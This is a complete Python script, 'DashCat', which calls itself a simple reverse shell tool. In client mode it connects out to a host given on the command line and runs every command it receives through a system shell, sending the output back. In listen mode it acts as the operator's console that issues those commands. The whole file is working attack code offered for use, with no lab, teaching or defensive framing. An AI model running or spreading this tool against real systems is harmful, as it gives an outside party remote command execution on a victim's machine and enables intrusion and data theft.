#!/usr/bin/env python3
import argparse
import socket
import subprocess
import sys

def server_loop(port):
    server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    
    try:
        server.bind(('0.0.0.0', port))
    except OSError as e:
        print(f"[!] Bind failed on port {port}: {e}. Is the port already in use?")
        sys.exit(1)

    server.listen(5)
    print(f"[*] Listening on 0.0.0.0:{port}")

    client_socket, addr = server.accept()
    print(f"[*] Accepted connection from {addr[0]}:{addr[1]}")

    try:
        while True:
            prompt_and_output = client_socket.recv(4096).decode('utf-8', errors='ignore')
            
            if not prompt_and_output:
                print("\n[*] Client disconnected.")
                break
            
            print(prompt_and_output, end='')
            command = input()
            
            client_socket.send(command.encode('utf-8'))
            
            if command.strip().lower() == 'exit':
                print("[*] Exiting server.")
                break

    except KeyboardInterrupt:
        print("\n[*] Exiting server.")
    except Exception as e:
        print(f"[!] Error: {e}")
    finally:
        client_socket.close()
        server.close()

def client_loop(target, port):
    client = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    prompt = "Hey, Dash? $ "

    try:
        client.connect((target, port))
        print(f"[*] Connected to {target}:{port}")

        client.send(prompt.encode('utf-8'))

        while True:
            command = client.recv(4096).decode('utf-8', errors='ignore').strip()
            
            if not command:
                continue
            
            if command.lower() == 'exit':
                break

            try:
                proc = subprocess.run(command, shell=True, capture_output=True, text=True, encoding='utf-8', errors='ignore')
                output = proc.stdout + proc.stderr
            except Exception as e:
                output = f"Failed to execute command: {e}\n"

            response = f"{output}{prompt}"
            client.send(response.encode('utf-8'))

    except ConnectionRefusedError:
        print(f"[!] Connection to {target}:{port} failed. Is the server listening?")
    except socket.gaierror:
        print(f"[!] Hostname could not be resolved: {target}")
    except Exception as e:
        print(f"[!] Error: {e}")
    finally:
        print("[*] Closing connection.")
        client.close()

def main():
    parser = argparse.ArgumentParser(
        description="DashCat - A simple reverse shell tool.",
        formatter_class=argparse.RawDescriptionHelpFormatter,
    )
    parser.add_argument('-l', '--listen', action='store_true', help='Listen mode (for server)')
    parser.add_argument('-p', '--port', type=int, required=True, help='Port number for communication')
    parser.add_argument('-t', '--target', type=str, help='Target host (for client mode)')

    args = parser.parse_args()

    if args.listen:
        server_loop(args.port)
    else:
        if not args.target:
            parser.error("Client mode requires -t/--target.")
        client_loop(args.target, args.port)

if __name__ == '__main__':
    main()